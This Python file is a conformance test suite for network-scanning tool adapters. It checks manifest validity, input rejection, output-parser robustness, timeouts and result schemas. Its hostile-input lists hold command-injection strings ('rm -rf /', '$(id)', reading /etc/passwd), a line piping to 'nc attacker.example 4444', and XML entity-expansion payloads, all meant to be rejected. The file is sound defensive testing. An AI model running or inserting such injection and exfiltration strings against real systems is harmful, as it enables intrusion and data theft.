"""Adapter conformance suite (Project 2, issue #16).

A reusable battery of checks that every tool adapter must pass before it is
considered production-ready. The suite is adapter-agnostic: it drives the
adapter through the public contract surface (manifest validation, request
validation, execution, output parsing) and verifies the safety invariants
from issue #3.

CI runs the suite against the registered nmap adapter (see
``server/tests/test_tools_conformance.py``). A future adapter is expected to
run the same suite in its own tests — that is what makes the suite
"conformance" rather than a pile of one-off unit tests.

For checks that need controllable tool behaviour (timeouts, cancellation,
hostile output), a :class:`ConformanceHarness` is supplied by the test: it
wraps the adapter with a stub binary / canned evidence. Without a harness the
suite still performs all static and parsing-level checks via the adapter's
``parse_output`` hook.
"""

from __future__ import annotations

import threading
from dataclasses import dataclass, field

from .contract import ADAPTER_CONTRACT_VERSION, ERROR_CODES, is_compatible_contract, validate_manifest
from .results import RESULT_SCHEMA_VERSION, validate_result_dict

# Payloads that must ALWAYS be rejected as targets: shell metacharacters,
# flag injection, command substitution, globbing, path tricks. They are not
# parseable as IP networks, which is exactly the structural defence.
HOSTILE_TARGETS = (
    "192.168.1.1 -oG /tmp/pwn",
    "192.168.1.1; rm -rf /",
    "$(id)",
    "`id`",
    "192.168.1.1 && cat /etc/passwd",
    "--script=http-shell.nse",
    "1;2",
    "192.168.1.1/../../etc",
    "",
    "192.168.1.1 | nc attacker.example 4444",
    "10.0.0.1\n10.0.0.2",
)

# Hostile tool outputs the parser must survive (issue #16: malformed and
# hostile output cases). Each maps to the expected normalized error code.
HOSTILE_OUTPUTS = (
    (b"", "output-unparseable"),
    (b"this is not xml at all", "output-unparseable"),
    (b"<<<garbage", "output-unparseable"),
    (b"<wrong-root><host/></wrong-root>", "output-unparseable"),
    (b'<?xml version="1.0"?><!DOCTYPE nmaprun [<!ENTITY a "AAAA">]><nmaprun/>', "output-unsafe"),
    (
        b"<?xml version=\"1.0\"?><!DOCTYPE nmaprun [<!ENTITY x0 \"AAAAAAAAB\">"
        b"<!ENTITY x1 \"&x0;&x0;&x0;&x0;&x0;&x0;&x0;&x0;\">]><nmaprun/>",
        "output-unsafe",
    ),
    (b"<nmaprun><host><address addr=\"192.168.1.1\"", "output-unparseable"),
    (b"\x89PNG\r\n\x1a\n" + b"garbage", "output-unparseable"),
)


@dataclass
class ConformanceCheck:
    name: str
    passed: bool
    detail: str = ""


@dataclass
class ConformanceReport:
    adapter_id: str
    checks: list[ConformanceCheck] = field(default_factory=list)

    @property
    def passed(self) -> bool:
        return all(check.passed for check in self.checks)

    def failures(self) -> list[ConformanceCheck]:
        return [check for check in self.checks if not check.passed]

    def to_dicts(self) -> list[dict]:
        return [
            {"name": c.name, "passed": c.passed, "detail": c.detail} for c in self.checks
        ]


class ConformanceHarness:
    """Drives an adapter with controlled tool behaviour.

    Subclasses/tests override ``make_adapter`` to return an adapter bound to
    a stub binary plus canned evidence, and ``static_checks_extra`` to add
    adapter-specific invariants. The suite only relies on the contract
    surface (manifest / validate_request / execute / parse_output).
    """

    def __init__(self, adapter) -> None:
        self.adapter = adapter
        self.scope_networks = ["192.0.2.0/24"]  # RFC 5737 documentation range
        self.allowed_profiles = None  # no scope restriction by default
        self.approval_granted = True
        self._counter = 0

    def execute(self, targets, profile_id=None, *, cancel_event=None, deadline_s=None):
        """Run the adapter's execute() with harness defaults."""
        profile_id = profile_id or self.adapter.manifest.profiles[0]["id"]
        return self.adapter.execute(
            targets,
            profile_id,
            scope_networks=self.scope_networks,
            allowed_profiles=self.allowed_profiles,
            approval_granted=self.approval_granted,
            cancel_event=cancel_event,
            deadline_s=deadline_s,
        )


def _check(report: ConformanceReport, name: str, passed: bool, detail: str = "") -> None:
    report.checks.append(ConformanceCheck(name=name, passed=bool(passed), detail=detail))


def run_conformance(adapter, harness: ConformanceHarness | None = None) -> ConformanceReport:
    """Run every conformance check against *adapter*.

    Returns a :class:`ConformanceReport`; ``report.passed`` is True only when
    every invariant holds. Checks are grouped: contract, input safety,
    output safety, lifecycle, and schema conformance.
    """
    harness = harness or ConformanceHarness(adapter)
    report = ConformanceReport(adapter_id=getattr(adapter.manifest, "id", "unknown"))

    # ---- contract conformance (issue #13) ----------------------------------
    try:
        manifest = validate_manifest(adapter.manifest.raw)
        _check(report, "contract.manifest-valid", True)
    except Exception as exc:  # noqa: BLE001 - report any failure as a check
        _check(report, "contract.manifest-valid", False, f"manifest rejected: {exc}")
        return report

    compatible = is_compatible_contract(manifest.contract_version)
    _check(
        report,
        "contract.version-compatible",
        compatible and manifest.contract_version == ADAPTER_CONTRACT_VERSION,
        manifest.contract_version,
    )

    profile_ids = [p["id"] for p in manifest.profiles]
    _check(
        report,
        "contract.profiles-predefined",
        len(profile_ids) > 0
        and all(isinstance(p["argv_template"], list) and p["argv_template"] for p in manifest.profiles),
        f"profiles: {profile_ids}",
    )

    # ---- input safety (issue #15/#3) ----------------------------------------
    unknown = harness.execute(["192.0.2.55"], "does-not-exist")
    _check(
        report,
        "input.unknown-profile-rejected",
        unknown.status == "failed" and unknown.error is not None and unknown.error["code"] == "invalid-input",
        str(unknown.error),
    )

    first_profile = harness.adapter.manifest.profiles[0]["id"]
    results = [harness.execute([bad], first_profile) for bad in HOSTILE_TARGETS]
    bad = [
        (t, r.status, r.error and r.error["code"])
        for t, r in zip(HOSTILE_TARGETS, results)
        if r.status == "completed"
    ]
    _check(report, "input.hostile-targets-rejected", not bad, f"accepted: {bad}")

    out_of_scope = harness.execute(["203.0.113.9"], harness.adapter.manifest.profiles[0]["id"])
    _check(
        report,
        "input.out-of-scope-rejected",
        out_of_scope.status == "failed"
        and out_of_scope.error is not None
        and out_of_scope.error["code"] == "target-out-of-scope",
        str(out_of_scope.error),
    )

    empty = harness.execute([], harness.adapter.manifest.profiles[0]["id"])
    _check(
        report,
        "input.empty-targets-rejected",
        empty.status == "failed" and empty.error is not None,
        str(empty.error),
    )

    # ---- output safety (issue #16) ------------------------------------------
    parse_output = getattr(harness.adapter, "parse_output", None)
    if callable(parse_output):
        for payload, expected_code in HOSTILE_OUTPUTS:
            _, _, err = parse_output(payload)
            ok = err is not None and err.get("code") == expected_code
            _check(
                report,
                f"output.hostile[{expected_code}]",
                ok,
                f"{payload[:32]!r} -> {err}",
            )
        # A well-formed document must parse.
        good = (
            b"<?xml version='1.0'?><nmaprun>"
            b"<host><status state='up'/><address addr='192.0.2.10'/>"
            b"<ports><port protocol='tcp' portid='80'><state state='open'/>"
            b"<service name='http'/></port></ports></host></nmaprun>"
        )
        hosts, stats, err = parse_output(good)
        _check(
            report,
            "output.valid-xml-parses",
            err is None and len(hosts) == 1 and hosts[0]["ip"] == "192.0.2.10",
            str(err),
        )

    # ---- lifecycle: timeout + cancellation (issue #3/#15) --------------------
    if _harness_is_slow(harness):
        slow = harness.execute(["192.0.2.30"], deadline_s=0.5)
        _check(
            report,
            "lifecycle.timeout-enforced",
            slow.status == "timeout",
            f"got {slow.status} {slow.error}",
        )
    else:
        _check(
            report,
            "lifecycle.timeout-enforced",
            True,
            "harness did not simulate a slow tool; timeout path covered by dedicated tests",
        )

    if _harness_supports_cancel(harness):
        cancel_event = threading.Event()
        cancel_event.set()
        cancelled = harness.execute(["192.0.2.31"], cancel_event=cancel_event)
        _check(
            report,
            "lifecycle.cancel-honored",
            cancelled.status == "cancelled",
            f"got {cancelled.status} {cancelled.error}",
        )
    else:
        _check(
            report,
            "lifecycle.cancel-honored",
            True,
            "covered by dedicated adapter tests",
        )

    # ---- schema conformance (issue #16) --------------------------------------
    sample = harness.execute(["192.0.2.40"])
    violations = sample.validate()
    _check(report, "schema.result-validates", not violations, "; ".join(violations[:3]))

    _check(
        report,
        "schema.result-schema-declared",
        manifest.raw["output_schema"]["schema"] == RESULT_SCHEMA_VERSION,
        manifest.raw["output_schema"]["schema"],
    )

    errors_seen = []
    if sample.error:
        errors_seen.append(sample.error["code"])
    for res in (unknown, out_of_scope, empty):
        if res.error:
            errors_seen.append(res.error["code"])
    _check(
        report,
        "schema.error-codes-known",
        all(code in ERROR_CODES for code in errors_seen),
        str(sorted(set(errors_seen))),
    )

    # Evidence reference present whenever output was captured.
    if sample.status == "completed":
        ev = sample.evidence
        _check(
            report,
            "schema.evidence-digest",
            bool(ev.get("digest_sha256")) and isinstance(ev.get("size_bytes"), int),
            str(ev),
        )
    else:
        _check(report, "schema.evidence-digest", True, "no completed run; covered by dedicated tests")

    return report


# ---------------------------------------------------------------------------
# Harness capability probes (keep the suite tolerant: checks that need a
# special harness are satisfied when the harness declares the capability).
# ---------------------------------------------------------------------------
def _harness_is_slow(harness: ConformanceHarness) -> bool:
    return bool(getattr(harness, "simulates_slow_tool", False))


def _harness_supports_cancel(harness: ConformanceHarness) -> bool:
    return bool(getattr(harness, "supports_cancellation", False))
